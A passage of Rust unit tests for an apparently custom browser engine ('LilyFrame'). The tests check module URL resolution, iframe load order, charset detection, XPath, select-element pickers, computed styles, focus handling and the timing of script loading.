        let page = format!(r##"{{"href":"{href}","document":{{"i":0,"t":"#document","c":[{{"i":1,"t":"html","a":{{}},"c":[{{"i":2,"t":"body","a":{{}},"c":[]}}]}}]}}}}"##);
        w.call("__lily_load", &page);
        w.call("__lily_run", "");
        for (specifier, base) in cases {
            let ours = w.call("__lily_resolve_pair", &format!("[{specifier:?},{base:?}]"));
            let url = w.eval(&format!("({expected})({specifier:?}, {base:?})"));
            assert_eq!(ours, url, "{specifier} from {base} on {href}");
        }
        for name in ["/lib/a.js", "/C:/x/a.js", "/C:", "/lib/a%20b.js", "/a.js?q"] {
            let ours = w.call("__lily_module_url", name);
            let url = w.eval(&format!("new URL({name:?}, location.href).href"));
            assert_eq!(ours, url, "import.meta.url of {name} on {href}");
        }
    }
    let w = World::new();
    const MAPPED: &str = r##"{"href":"http://site.test/m.html","document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
     {"i":3,"t":"script","a":{"type":"importmap"},"r":"{\"imports\":{\"/lib/b.js\":\"/other/b.js\",\"dep\":\"/lib/dep/index.js\"}}"}
    ]}]}]}}"##;
    w.call("__lily_load", MAPPED);
    w.call("__lily_run", "");
    assert_eq!(w.call("__lily_resolve_pair", r#"["./b.js","/lib/a.js"]"#), "/other/b.js", "{:?}", w.host.console);
    assert_eq!(w.call("__lily_resolve_pair", r#"["dep","/lib/a.js"]"#), "/lib/dep/index.js");
    assert_eq!(w.call("__lily_module_url", "/lib/a.js"), "http://site.test/lib/a.js");
    // (The page itself reaches none of them: they are the host's, not globals.)
    assert_eq!(w.eval("[typeof __lily_resolve, typeof __lily_module_url, typeof __lily_load].join()"), "undefined,undefined,undefined");
}

#[test]
fn an_iframe_put_in_has_its_blank_page_loaded_at_once_and_any_other_page_after_the_timers_due() {
    // Edge 158's order: the initial about:blank's load event before the inserting script goes on (again when the
    // iframe is put back), a srcdoc's or a new src's after a setTimeout 0 made before it.
    let w = World::new();
    const PAGE: &str = r##"{"href":"http://site.test/m.html","document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[]}]}]}}"##;
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        "var log = [];
         function make(id, setup) { const f = document.createElement('iframe'); f.onload = () => log.push(id); if (setup) setup(f); return f; }
         setTimeout(() => log.push('timeout'), 0);
         document.body.append(make('blank')); log.push('after blank');
         document.body.append(make('srcdoc', (f) => { f.srcdoc = '<b>x</b>'; })); log.push('after srcdoc');
         const again = make('again'); document.body.append(again); again.src = 'about:blank'; log.push('after src');
         const back = make('back'); document.body.append(back); back.remove(); document.body.append(back); log.push('after back');
         const ids = [setTimeout(() => {}, 5), setTimeout(() => {}, 5)].join();",
    );
    w.call("__lily_pump", "100");
    assert_eq!(
        w.eval("log.join()"),
        "blank,after blank,after srcdoc,again,after src,back,back,after back,timeout,srcdoc,again"
    );
    // The engine's own timers take none of the page's timer ids.
    assert_eq!(w.eval("ids"), "2,3");
}

#[test]
fn a_pages_encoding_is_what_its_meta_declares_as_the_html_parsers_prescan_finds_it() {
    // document.characterSet (charset, inputEncoding) of a page parsed from its text: the Encoding Standard's name of
    // the label its first usable meta declares (a charset attribute, or content with http-equiv=content-type), UTF-16
    // as UTF-8 and x-user-defined as windows-1252 (HTML's prescan), UTF-8 when nothing does; an about:srcdoc page's is
    // UTF-8 whatever it says.
    let cases = [
        ("<!doctype html><meta charset=\"latin1\">", "windows-1252"),
        ("<!-- <meta charset=koi8-r> --><META HTTP-EQUIV='Content-Type' CONTENT='text/html; charset=\"ISO-8859-2\"'>", "ISO-8859-2"),
        ("<meta content='text/html; charset=koi8-r'><meta charset=gbk>", "GBK"),
        ("<meta charset='utf-16le'>", "UTF-8"),
        ("<meta charset=x-user-defined>", "windows-1252"),
        ("<meta charset=nonsense><meta charset=' Shift_JIS '>", "Shift_JIS"),
        ("<p title='<meta charset=big5>'>no</p>", "UTF-8"),
        ("<title>none</title>", "UTF-8"),
    ];
    for (href, (html, expected)) in cases.iter().map(|c| ("http://site.test/m.html", *c)).chain([("about:srcdoc", ("<meta charset=koi8-r>", "UTF-8"))]) {
        let w = World::new();
        w.call("__lily_load", &format!("{{\"href\":\"{href}\",\"html\":{html:?}}}"));
        w.call("__lily_run", "");
        assert_eq!(
            w.eval("[document.characterSet, document.charset, document.inputEncoding].join()"),
            [expected; 3].join(","),
            "{html} at {href}"
        );
    }
}

#[test]
fn xpath_gives_what_edge_gives() {
    // document.evaluate on an HTML page: each expression's result as Edge 158 gives it (its axes, predicates, core
    // functions, comparisons, an HTML document's names whatever their case, SVG's elements in their own namespace, and
    // its errors).
    let w = World::new();
    let html = "<!DOCTYPE html><html><head><title>T</title></head><body>\
        <div id=\"a\" class=\"x\">one <b>two</b> three<!-- c --></div>\
        <ul id=\"list\"><li value=\"1\">A</li><li value=\"2\" data-k=\"z\">B</li><li value=\"3\">C</li></ul>\
        <p id=\"p\">Hello <span id=\"s\" title=\"t\">world</span></p>\
        <svg id=\"g\" xmlns=\"http://www.w3.org/2000/svg\"><circle r=\"5\"/></svg></body></html>";
    w.call("__lily_load", &format!("{{\"href\":\"http://site.test/x.html\",\"html\":{html:?}}}"));
    w.call("__lily_run", "");
    let cases = [
        ("count(//DIV)", "1"), ("name(//li[2])", "\"li\""), ("string(//li[2]/@data-k)", "\"z\""), ("count(//li[@value > 1])", "2"),
        ("string(//li[last()])", "\"C\""), ("string(//b/..)", "\"one two three\""), ("name(//b/ancestor::*[1])", "\"div\""),
        ("string(//li[3]/preceding-sibling::li[1])", "\"B\""), ("translate('abcabc', 'abc', 'AB')", "\"ABAB\""),
        ("substring('12345', 1.5, 2.6)", "\"234\""), ("substring('12345', -42, 1 div 0)", "\"12345\""), ("round(-0.5)", "0"),
        ("number('1e3')", "NaN"), ("sum(//li/@value)", "6"), ("string(id('s'))", "\"world\""), ("count(id('a s list'))", "3"),
        ("count(//svg)", "0"), ("count(//*[local-name()='circle'])", "1"), ("-7 mod 3", "-1"), ("//li != 'B'", "true"),
        ("true() = 'x'", "true"), ("count(//li | //b)", "4"), ("string($x)", "\"\""), ("1.5e3", "SyntaxError"),
        ("count($x)", "SyntaxError"), ("x:y", "NamespaceError"), ("//li[@value =]", "SyntaxError"),
    ];
    for (expression, expected) in cases {
        let got = w.eval(&format!(
            "(() => {{ try {{ const r = document.evaluate({expression:?}, document, null, 0, null); \
             return r.resultType === 1 ? String(r.numberValue) : r.resultType === 2 ? JSON.stringify(r.stringValue) : String(r.booleanValue); \
             }} catch (e) {{ return e.name; }} }})()"
        ));
        assert_eq!(got, expected, "{expression}");
    }
    // Iterators go invalid when the document changes; snapshots stay.
    assert_eq!(
        w.eval("const it = document.evaluate('//li', document, null, XPathResult.ORDERED_NODE_ITERATOR_TYPE, null); it.iterateNext().textContent + it.invalidIteratorState"),
        "Afalse"
    );
    assert_eq!(w.eval("document.body.append('x'); [it.invalidIteratorState, (() => { try { it.iterateNext(); } catch (e) { return e.name; } })()].join()"), "true,InvalidStateError");
}

fn select_world() -> World {
    let w = World::new();
    w.call("__lily_load", r##"{"href":"file:///site/test.html","viewport":[480,320,1],"document":{"i":0,"t":"#document","c":[
        {"i":1,"t":"html","c":[{"i":2,"t":"body","c":[
            {"i":3,"t":"select","a":{"aria-controls":"results"},"c":[
                {"i":4,"t":"option","a":{"value":"name"},"c":[{"i":5,"x":"Name"}]},
                {"i":6,"t":"optgroup","a":{"label":"Usage"},"c":[
                    {"i":7,"t":"option","a":{"disabled":""}},
                    {"i":8,"t":"option","a":{"hidden":""}},
                    {"i":9,"t":"option","a":{"value":"players","label":"Players"}},
                    {"i":10,"t":"option","a":{"value":"uptime","selected":""}}
                ]},
                {"i":11,"t":"optgroup","a":{"disabled":""},"c":[{"i":12,"t":"option"}]}
            ]},{"i":13,"t":"button","a":{"id":"next"}}
        ]}]}
    ]}}"##);
    w.call("__lily_run", "");
    w.eval(
        "const s = document.querySelector('select'), changes = [], popup = () => document.querySelector('[role=listbox]');
         s.getBoundingClientRect = () => ({ top: 265, left: 320, width: 140, height: 36, bottom: 301 });
         for (const t of ['input', 'change']) document.body.addEventListener(t, e => changes.push(e.type + ':' + e.target.value));
         s.focus()",
    );
    w
}

fn select_key(w: &World, key: &str) -> String {
    w.call("__lily_event", &format!(r#"{{"class":"keyboard","target":"active","type":"keydown","init":{{"key":"{key}"}}}}"#))
}

#[test]
fn single_select_waits_for_confirmation_and_updates_the_native_caption_in_both_directions() {
    let w = select_world();
    assert_eq!(select_key(&w, "Enter"), "prevented");
    assert_eq!(w.eval("popup().querySelectorAll('[role=option]').length + ':' + (parseFloat(popup().style.top) < 265)"), "5:true");
    select_key(&w, "ArrowUp");
    assert_eq!(w.eval("s.value + '|' + changes.join()"), "uptime|");
    select_key(&w, "Escape");
    assert_eq!(w.eval("s.value + '|' + popup() + '|' + s.getAttribute('aria-controls')"), "uptime|null|results");
    select_key(&w, " ");
    select_key(&w, "ArrowUp");
    select_key(&w, "Enter");
    assert_eq!(w.eval("changes.join() + '|' + s.selectedIndex + '|' + (document.activeElement === s)"), "input:players,change:players|3|true");
    let records = w.call("__lily_mutations", "");
    assert!(records.contains(r#""i":10,"n":"selected","v":false"#), "{records}");
    assert!(records.contains(r#""i":9,"n":"selected","v":true"#), "{records}");
    select_key(&w, "ArrowUp");
    assert_eq!(w.eval("s.value"), "name");
    select_key(&w, "End");
    select_key(&w, "ArrowDown");
    assert_eq!(w.eval("s.value + '|' + changes.length"), "uptime|6");
    select_key(&w, "Enter");
    select_key(&w, "Tab");
    assert_eq!(w.eval("document.activeElement.id + '|' + popup()"), "next|null");
}

/// A page that says nothing of its theme is a light one, its list too, whatever the user's theme; its list is of the field's
/// font, against it. One with LilyFrame's own colours keeps the list of its manner.
#[test]
fn a_select_s_list_is_of_its_page_s_theme() {
    let page = |style: &str| {
        let w = World::new();
        w.call("__lily_load", r##"{"href":"file:///site/test.html","viewport":[480,320,1],"colorScheme":"dark","document":{"i":0,"t":"#document","c":[
            {"i":1,"t":"html","a":{"style":"STYLE"},"c":[{"i":2,"t":"body","c":[{"i":3,"t":"select","c":[{"i":4,"t":"option","c":[{"i":5,"x":"Name"}]}]}]}]}
        ]}}"##.replace("STYLE", style).as_str());
        w.call("__lily_run", "");
        w.eval("const s = document.querySelector('select'), own = getComputedStyle;
            s.getBoundingClientRect = () => ({ top: 20, left: 20, width: 140, height: 36, right: 160, bottom: 56 });
            globalThis.getComputedStyle = window.getComputedStyle = (e, p) => own(e, p); s.focus()");
        select_key(&w, "Enter");
        w.eval("const l = document.querySelector('[role=listbox]'); l.style.top + ' ' + l.style.background + ' ' + l.style.borderRadius")
    };
    assert_eq!(page(""), "56px white ");
    assert!(page("--lf-surface: #123456").starts_with("65px "), "{}", page("--lf-surface: #123456"));
}

#[test]
fn single_select_handles_cancellation_custom_pickers_and_stale_options() {
    let w = select_world();
    let click = || w.call("__lily_event", r#"{"class":"mouse","type":"click","target":3}"#);
    w.eval("s.click(); s.addEventListener('click', e => e.preventDefault(), { once: true })");
    click();
    assert_eq!(w.eval("String(popup())"), "null");
    w.eval("s.addEventListener('click', () => s.setAttribute('aria-expanded', 'true'), { once: true })");
    click();
    assert_eq!(w.eval("String(popup())"), "null");
    w.eval("s.removeAttribute('aria-expanded'); s.addEventListener('keydown', e => e.preventDefault(), { once: true })");
    select_key(&w, "Home");
    assert_eq!(w.eval("s.value"), "uptime");
    click();
    assert_eq!(w.eval("s.getAttribute('aria-expanded')"), "true");
    select_key(&w, "Home");
    w.eval("s.firstElementChild.remove()");
    select_key(&w, "Enter");
    assert_eq!(w.eval("s.value + '|' + changes.length + '|' + popup()"), "uptime|0|null");
    click();
    w.call("__lily_viewport", "[360,240,1]");
    assert_eq!(w.eval("String(popup())"), "null");
    click();
    w.eval("s.remove()");
    w.call("__lily_mutations", "");
    assert_eq!(w.eval("String(popup())"), "null");
}

#[test]
fn single_select_show_picker_requires_activation_and_scripted_selection_does_not_dispatch_events() {
    let w = select_world();
    w.eval("const attempt = () => { try { s.showPicker(); return 'ok' } catch (e) { return e.name } }");
    assert_eq!(w.eval("attempt()"), "NotAllowedError");
    w.eval("s.disabled = true");
    assert_eq!(w.eval("attempt()"), "InvalidStateError");
    w.eval("s.disabled = false; s.focus()");
    select_key(&w, "Shift");
    assert_eq!(w.eval("attempt() + '|' + attempt() + '|' + !!popup()"), "ok|NotAllowedError|true");
    w.eval("document.querySelector('button').focus()");
    assert_eq!(w.eval("String(popup())"), "null");
    w.eval("s.selectedIndex = 0");
    assert_eq!(w.eval("s.value + '|' + changes.length"), "name|0");
    let records = w.call("__lily_mutations", "");
    assert!(records.contains(r#""i":10,"n":"selected","v":false"#), "{records}");
    assert!(records.contains(r#""i":4,"n":"selected","v":true"#), "{records}");
}

#[test]
fn single_select_type_ahead_cycles_and_scroll_or_blur_cancels_the_preview() {
    let w = select_world();
    w.eval("s.add(new Option('Plans', 'plans')); s.add(new Option('Play time', 'time'))");
    select_key(&w, "p");
    assert_eq!(w.eval("s.value"), "plans");
    select_key(&w, "p");
    assert_eq!(w.eval("s.value"), "time");
    select_key(&w, "Enter");
    select_key(&w, "p");
    select_key(&w, "l");
    select_key(&w, "a");
    select_key(&w, "n");
    select_key(&w, "Enter");
    assert_eq!(w.eval("s.value"), "plans");
    select_key(&w, "Enter");
    select_key(&w, "Home");
    w.call("__lily_scrolled", "[null,0,50]");
    assert_eq!(w.eval("s.value + '|' + popup()"), "plans|null");
    select_key(&w, "Enter");
    w.eval("s.hidden = true");
    w.call("__lily_mutations", "");
    assert_eq!(w.eval("s.value + '|' + popup()"), "plans|null");
}

#[test]
fn single_select_leaves_list_boxes_and_disabled_fields_alone() {
    let w = select_world();
    for setup in ["s.multiple = true", "s.multiple = false; s.size = 3", "s.size = 1; s.disabled = true"] {
        w.eval(setup);
        w.call("__lily_event", r#"{"class":"mouse","type":"click","target":3}"#);
        select_key(&w, "Enter");
        assert_eq!(w.eval("String(popup())"), "null", "{setup}");
    }
}

/// A press on a list box's row chooses it, alone or with Ctrl and Shift where several can be, and tells the page and the
/// host; the arrows go to the row beside. (The host chose it by itself: the page never heard of it.)
#[test]
fn a_list_boxes_rows_are_chosen_by_the_user() {
    let w = select_world();
    let press = |row: u32, with: &str| w.call("__lily_event", &format!(r#"{{"class":"mouse","type":"click","target":{row},"init":{{{with}}}}}"#));
    let chosen = "[...s.selectedOptions].map(o => o.value || o.label).join() + '|' + changes.splice(0).join()";
    w.eval("s.size = 4");
    w.call("__lily_mutations", "");
    press(9, "");
    assert_eq!(w.eval(chosen), "players|input:players,change:players");
    let records = w.call("__lily_mutations", "");
    assert!(records.contains(r#""i":10,"n":"selected","v":false"#) && records.contains(r#""i":9,"n":"selected","v":true"#), "{records}");
    // The same row, one that cannot be: nothing.
    press(9, "");
    press(7, "");
    assert_eq!(w.eval(chosen), "players|");
    select_key(&w, "ArrowDown");
    assert_eq!(w.eval(chosen), "uptime|input:uptime,change:uptime");
    w.eval("s.multiple = true");
    press(4, "\"ctrlKey\":true");
    assert_eq!(w.eval("s.selectedOptions.length"), "2");
    press(4, "\"ctrlKey\":true");
    assert_eq!(w.eval("s.selectedOptions.length + s.value"), "1uptime");
    press(4, "");
    press(10, "\"shiftKey\":true");
    assert_eq!(w.eval("[...s.selectedOptions].map(o => o.value).join()"), "name,players,uptime");
}

/// A list whose page draws it and its picker (`appearance: base-select`): the host is told where the picker goes, the
/// list's own options are in it and take the focus, and a press on one chooses it.
#[test]
fn a_picker_the_page_draws_holds_the_lists_own_options() {
    let mut w = select_world();
    w.host.computed.insert("3\t", vec![("appearance", "base-select"), ("display", "inline-flex")]);
    w.host.computed.insert("3\tpicker(select)", vec![("appearance", "base-select")]);
    let click = |w: &World, on: u32| w.call("__lily_event", &format!(r#"{{"class":"mouse","type":"click","target":{on}}}"#));
    let picker = |w: &World| {
        let records = w.call("__lily_mutations", "");
        let at = records.rfind(r#""n":"picker","v":""#).map(|at| at + r#""n":"picker","v":""#.len());
        at.map(|at| records[at..].split('"').next().unwrap_or("").to_string())
    };
    click(&w, 3);
    // (At 265 of 320 px: over the list, where there is the most room.)
    assert_eq!(picker(&w).as_deref(), Some("320 ^55 140 265"));
    assert_eq!(w.eval("String(popup()) + '|' + document.activeElement.value"), "null|uptime");
    assert_eq!(w.eval("[s.matches(':open'), s.matches(':modal'), document.querySelectorAll('select:open').length].join()"), "true,false,1");
    select_key(&w, "ArrowUp");
    assert_eq!(w.eval("document.activeElement.value + '|' + s.value + '|' + changes.length"), "players|uptime|0");
    click(&w, 4);
    assert_eq!(picker(&w).as_deref(), Some(""));
    assert_eq!(w.eval("s.value + '|' + changes.join() + '|' + (document.activeElement === s)"), "name|input:name,change:name|true");
    // Escape closes it, and so does the focus elsewhere.
    click(&w, 3);
    select_key(&w, "Escape");
    assert_eq!(picker(&w).as_deref(), Some(""));
    click(&w, 3);
    w.eval("next.focus()");
    assert_eq!(picker(&w).as_deref(), Some(""));
    assert_eq!(w.eval("s.value + s.matches(':open')"), "namefalse");
}

/// `<selectedcontent>` in a list's button holds what its chosen option does, from the page's reading on.
#[test]
fn a_selectedcontent_holds_the_chosen_options_content() {
    let w = World::new();
    w.call("__lily_load", r##"{"href":"file:///site/test.html","viewport":[480,320,1],"document":{"i":0,"t":"#document","c":[
        {"i":1,"t":"html","c":[{"i":2,"t":"body","c":[{"i":3,"t":"select","c":[
            {"i":4,"t":"button","c":[{"i":5,"t":"selectedcontent"}]},
            {"i":6,"t":"option","c":[{"i":7,"t":"b","c":[{"i":8,"x":"One"}]}]},
            {"i":9,"t":"option","c":[{"i":10,"x":"Two"}]}
        ]}]}]}
    ]}}"##);
    w.call("__lily_run", "");
    let shown = "document.querySelector('selectedcontent').innerHTML";
    assert_eq!(w.eval(shown), "<b>One</b>");
    w.eval("document.querySelector('select').selectedIndex = 1");
    assert_eq!(w.eval(shown), "Two");
}

/// The body's own offsets are 0, its margin told in those of what it holds (CSSOM View §7.1).
#[test]
fn the_bodys_offsets_are_none() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    assert_eq!(w.eval("[document.body.offsetTop, document.body.offsetLeft].join()"), "0,0");
}

/// `column-rule` of a repeated rule: its parts are repeated together (Edge 159).
#[test]
fn a_repeated_gap_rule_is_written_whole() {
    let mut w = select_world();
    let mut said = |width: &'static str, style: &'static str, color: &'static str| {
        w.host.computed.insert("3\t", vec![("column-rule-width", width), ("column-rule-style", style), ("column-rule-color", color)]);
        w.eval("document.body.dataset.n = (document.body.dataset.n || '') + 1; getComputedStyle(s).columnRule")
    };
    assert_eq!(said("3px", "none", "rgb(1, 2, 3)"), "3px rgb(1, 2, 3)");
    assert_eq!(said("repeat(2, 10px)", "repeat(2, none)", "repeat(2, rgb(1, 2, 3))"), "repeat(2, 10px rgb(1, 2, 3))");
    assert_eq!(said("repeat(2, 10px), 3px", "repeat(2, none), solid", "repeat(2, rgb(1, 2, 3)), blue"), "repeat(2, 10px rgb(1, 2, 3)), 3px solid blue");
    assert_eq!(said("repeat(2, 10px)", "solid", "red"), "repeat(2, 10px solid red)");
}

/// The host is told of the custom elements defined, once each, and again of one put back in the page: `:defined` is of no
/// attribute.
#[test]
fn the_host_is_told_which_custom_elements_are_defined() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.call("__lily_mutations", "");
    let told = || w.call("__lily_mutations", "").matches(r#""n":"defined","v":true"#).count();
    w.eval("document.body.innerHTML = '<x-a></x-a><x-a></x-a><x-b></x-b>'");
    assert_eq!(told(), 0);
    w.eval("customElements.define('x-a', class extends HTMLElement {})");
    assert_eq!((told(), told()), (2, 0));
    w.eval("var made = document.createElement('x-a')");
    assert_eq!(told(), 0, "not in the page");
    w.eval("document.body.append(made)");
    assert_eq!(told(), 1);
}

/// `float` is a name of a style as every property's, beside `cssFloat` (it was left out, and `style.float = 'right'` did nothing).
#[test]
fn float_is_a_name_of_a_style_too() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    // (Chrome 152's answers.)
    assert_eq!(
        w.eval(
            "const st = document.createElement('p').style; const said = ['float' in st, JSON.stringify(st.float)];
             st.float = 'right'; said.push(st.cssText, st.cssFloat, st.float); st.float = null; said.push(JSON.stringify(st.cssText)); st.cssFloat = 'left'; said.push(st.float);
             const sheet = new CSSStyleSheet(); sheet.replaceSync('p { float: left }'); const rule = sheet.cssRules[0].style; said.push(rule.float); rule.float = 'none'; said.push(rule.cssText); said.join(' | ')"
        ),
        "true | \"\" | float: right; | right | right | \"\" | left | left | float: none;"
    );
}

/// `getComputedStyle` over the host's resolved values: longhands as it says them, shorthands made of them as Chromium 152
/// writes them, logical names and aliases theirs, a pseudo-element's its own, custom properties; an older host's
/// declarations when it resolves none.
#[test]
fn a_computed_style_is_the_hosts_resolved_values() {
    let mut w = World::new();
    w.host.computed.insert(
        "5\t",
        vec![
            ("display", "block"), ("color", "rgb(255, 0, 0)"), ("font-size", "16px"), ("line-height", "normal"), ("position", "static"), ("opacity", "1"),
            ("margin-top", "1px"), ("margin-right", "2px"), ("margin-bottom", "1px"), ("margin-left", "2px"),
            ("padding-top", "3px"), ("padding-right", "3px"), ("padding-bottom", "3px"), ("padding-left", "3px"),
            ("border-top-width", "1px"), ("border-right-width", "1px"), ("border-bottom-width", "1px"), ("border-left-width", "1px"),
            ("border-top-style", "solid"), ("border-right-style", "solid"), ("border-bottom-style", "solid"), ("border-left-style", "solid"),
            ("border-top-color", "rgb(0, 0, 0)"), ("border-right-color", "rgb(0, 0, 0)"), ("border-bottom-color", "rgb(0, 0, 0)"), ("border-left-color", "rgb(0, 0, 0)"),
            ("border-top-left-radius", "4px"), ("border-top-right-radius", "8px"), ("border-bottom-right-radius", "4px"), ("border-bottom-left-radius", "8px"),
            ("overflow-x", "hidden"), ("overflow-y", "auto"), ("direction", "ltr"), ("writing-mode", "horizontal-tb"), ("user-select", "none"), ("appearance", "none"),
            ("flex-grow", "1"), ("flex-shrink", "1"), ("flex-basis", "0%"), ("background-image", "url(\"a.png\")"), ("--gap", "1px"),
        ],
    );
    w.host.computed.insert("5\tbefore", vec![("display", "block"), ("content", "none"), ("color", "rgb(0, 0, 255)")]);
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("const label = document.getElementById('label'), style = getComputedStyle(label)");
    for (name, value) in [
        ("color", "rgb(255, 0, 0)"), ("line-height", "normal"), ("position", "static"), ("opacity", "1"), ("--gap", "1px"), ("--none", ""), ("nope", ""),
        ("margin", "1px 2px"), ("padding", "3px"), ("border", "1px solid rgb(0, 0, 0)"), ("border-top", "1px solid rgb(0, 0, 0)"), ("border-width", "1px"),
        ("border-radius", "4px 8px"), ("overflow", "hidden auto"), ("flex", "1 1 0%"), ("margin-inline-start", "2px"), ("margin-inline", "2px"),
        ("padding-block-end", "3px"), ("-webkit-user-select", "none"), ("-webkit-appearance", "none"), ("background-image", "url(\"file:///site/a.png\")"),
    ] {
        assert_eq!(w.eval(&format!("style.getPropertyValue('{name}')")), value, "{name}");
    }
    assert_eq!(w.eval("[style.fontSize, style.marginInlineStart, style['border-top-width'], style.webkitUserSelect, style.cssFloat].join()"), "16px,2px,1px,none,");
    assert_eq!(w.eval("style.length + ' ' + style[0] + ' ' + [...style].includes('--gap') + ' ' + style.getPropertyPriority('color')"), "40 appearance false ");
    // A pseudo-element's own, asked by either name; one that is no pseudo-element's name is the element's.
    assert_eq!(w.eval("['::before', ':before', 'before', '', null].map((p) => getComputedStyle(label, p).color).join('|')"),
        "rgb(0, 0, 255)|rgb(0, 0, 255)|rgb(255, 0, 0)|rgb(255, 0, 0)|rgb(255, 0, 0)");
    // It is read-only and live: another answer after a change.
    assert_eq!(w.eval("style.color + style.color; try { style.color = 'blue'; 'set' } catch (e) { e.name }"), "NoModificationAllowedError");
    w.host.computed.get_mut("5\t").unwrap()[1].1 = "rgb(0, 128, 0)";
    assert_eq!(w.eval("label.className = 'c'; style.color"), "rgb(0, 128, 0)");
    // Taken out of the page, it has none.
    assert_eq!(w.eval("label.remove(); JSON.stringify([style.color, style.length])"), r#"["",0]"#);
}

/// The host is told when a script takes the focus away (`blur()`, the focused element made to leave by one the host does
/// not show), and nothing when another of its elements takes it (its own `focus` says so).
#[test]
fn a_script_that_blurs_the_focused_element_tells_the_host() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let told = |w: &World| w.host.asked.iter().filter(|(op, _)| op == "focus" || op == "blur").map(|(op, arg)| format!("{op}{arg}")).collect::<Vec<_>>().join(" ");
    w.eval("const go = document.getElementById('go'), label = document.getElementById('label'); label.tabIndex = 0; go.focus(); label.focus()");
    assert_eq!(told(&w), "focus8 visible focus5 visible");
    w.eval("go.blur(); label.blur(); label.blur()");
    assert_eq!(told(&w), "focus8 visible focus5 visible blur");
    // (A handler of the blur that focuses something else: the last word is its.)
    w.eval("go.focus(); go.onblur = () => label.focus(); go.blur()");
    assert_eq!(told(&w), "focus8 visible focus5 visible blur focus8 visible blur focus5 visible");
    assert_eq!(w.eval("document.activeElement.id"), "label");
}

/// A script a page from the web inserts runs once its file came, the page going on until then (its timers, its frames);
/// those the page made not `async` in the order they were inserted; an inline one at once.
#[test]
fn an_inserted_script_runs_once_its_file_came() {
    let mut w = World::new();
    for (name, coming) in [("/slow.js", true), ("/quick.js", false), ("/one.js", true), ("/two.js", false), ("https://cdn.test/three.js", true)] {
        w.host.web_scripts.insert(name.into(), (format!("ran.push('{name}')"), coming));
    }
    let page = PAGE.replacen(r#""href":"file:///site/page.html""#, r#""href":"https://net.test/app/page","network":true"#, 1);
    w.call("__lily_load", &page);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.ran = []; globalThis.loaded = [];
         const add = (src, ordered) => { const s = document.createElement('script'); if (ordered) s.async = false; s.onload = () => loaded.push(src); s.src = src; document.body.appendChild(s); };
         add('/slow.js'); add('/quick.js'); add('/one.js', true); add('../two.js', true); add('https://cdn.test/three.js', true);
         const inline = document.createElement('script'); inline.text = \"ran.push('inline')\"; document.body.appendChild(inline);
         setTimeout(() => ran.push('timer'), 1);",
    );
    assert_eq!(w.eval("ran.join()"), "inline");
    w.call("__lily_pump", "1000");
    w.call("__lily_pump", "1010");
    assert_eq!(w.eval("ran.join()"), "inline,/quick.js,timer");
    // (Asked again soon, should the wake of its answer be lost.)
    let due: f64 = w.call("__lily_next", "").parse().unwrap();
    assert!(due <= 1110.0, "{due}");
    w.host.web_scripts.get_mut("https://cdn.test/three.js").unwrap().1 = false;
    w.host.web_scripts.get_mut("/slow.js").unwrap().1 = false;
    w.call("__lily_pump", "1020");
    assert_eq!(w.eval("ran.join()"), "inline,/quick.js,timer,/slow.js");
    w.host.web_scripts.get_mut("/one.js").unwrap().1 = false;
    w.call("__lily_pump", "1030");
    assert_eq!(w.eval("ran.slice(4).join()"), "/one.js,/two.js,https://cdn.test/three.js");
    assert_eq!(w.eval("loaded.join()"), "/quick.js,/slow.js,/one.js,../two.js,https://cdn.test/three.js");
}

/// Resuming the parser after one slow download must not put every remaining
/// deferred script into one entry to the engine, beyond the host's deadline.
#[test]
fn a_resumed_deferred_script_yields_before_the_next_after_a_full_slice() {
    let mut w = World::new();
    for file in ["/one.js", "/two.js"] {
        let code = format!("{{const end = Date.now() + 60; while (Date.now() < end) {{}} order.push('{file}')}}");
        w.host.web_scripts.insert(file.into(), (code, file == "/one.js"));
    }
    w.call(
        "__lily_load",
        r##"{"href":"https://net.test/","network":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","c":[
          {"i":2,"t":"head","c":[
           {"i":3,"t":"script","r":"globalThis.order=[];document.addEventListener('DOMContentLoaded',()=>order.push('ready'));addEventListener('load',()=>order.push('load'))"},
           {"i":4,"t":"script","a":{"src":"/one.js","defer":""}},
           {"i":5,"t":"script","a":{"src":"/two.js","defer":""}}]},
          {"i":6,"t":"body"}]}]}}"##,
    );
    w.call("__lily_run", "");
    assert_eq!(w.eval("order.join()"), "");
    w.host.web_scripts.get_mut("/one.js").unwrap().1 = false;
    assert_eq!(w.call("__lily_pump", "1000"), "1000");
    assert_eq!(w.eval("order.join() + ':' + document.readyState"), "/one.js:interactive");
    assert_eq!(w.call("__lily_pump", "1016"), "1016");
    assert_eq!(w.eval("order.join()"), "/one.js,/two.js");
    w.call("__lily_pump", "1032");
    assert_eq!(w.eval("order.join() + ':' + document.readyState"), "/one.js,/two.js,ready,load:complete");
}

/// A page from the web reads its document as its scripts' files come: a script the parser met waits for its file, and what
/// is after it with it, the page going on (timers, a script that came); one with `async` waits for its own alone, and
/// holds `load` only.
#[test]
fn a_pages_own_scripts_run_as_their_files_come() {
    let mut w = World::new();
    for name in ["/first.js", "/app/second.js", "/late.js", "https://cdn.test/any.js"] {
        w.host.web_scripts.insert(name.into(), (format!("log('{name}')"), true));
    }
    w.host.web_scripts.insert("/there.js".into(), ("log('/there.js')".into(), false));
    w.call(
        "__lily_load",
        r##"{"href":"https://net.test/app/page","network":true,"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[
         {"i":2,"t":"head","a":{},"c":[
          {"i":3,"t":"script","a":{},"r":"globalThis.ran = []; const log = (what) => ran.push(what + (document.body ? '+' + document.querySelectorAll('p').length : '')); log('inline'); addEventListener('load', () => log('load')); document.addEventListener('DOMContentLoaded', () => log('read')); setTimeout(() => { log(document.readyState); document.head.append(document.createElement('meta')); }, 1)"},
          {"i":5,"t":"script","a":{"src":"https://cdn.test/any.js","async":""},"c":[]},
          {"i":6,"t":"script","a":{"src":"/late.js","defer":"","onload":"log('late loaded')"},"c":[]},
